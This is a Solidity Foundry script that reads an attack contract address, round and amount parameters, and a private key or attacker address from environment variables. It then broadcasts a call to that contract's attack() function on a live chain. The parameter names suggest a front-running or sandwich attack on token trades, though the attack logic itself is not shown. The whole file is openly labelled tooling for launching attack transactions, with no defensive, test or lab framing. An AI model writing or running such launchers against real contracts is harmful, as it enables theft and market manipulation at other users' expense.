// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import {Vm} from "./Common.sol";
interface IAttack { function attack(uint64,uint64,uint256,address) external; }
contract Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    function run() external {
        address target = vm.envAddress("ATTACK_CONTRACT");
        uint256 round = vm.envUint("ROUND");
        uint256 through = vm.envUint("THROUGH");
        uint256 frontIn = vm.envUint("FRONT_IN");
        address tokenOut = vm.envAddress("TOKEN_OUT");
        bool confirm = vm.envOr("CONFIRM_BROADCAST", false);
        if (confirm) {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
        } else {
            address sender = vm.envAddress("ATTACKER_ADDRESS");
            vm.startBroadcast(sender);
        }
        IAttack(target).attack(uint64(round), uint64(through), frontIn, tokenOut);
        vm.stopBroadcast();
    }
}
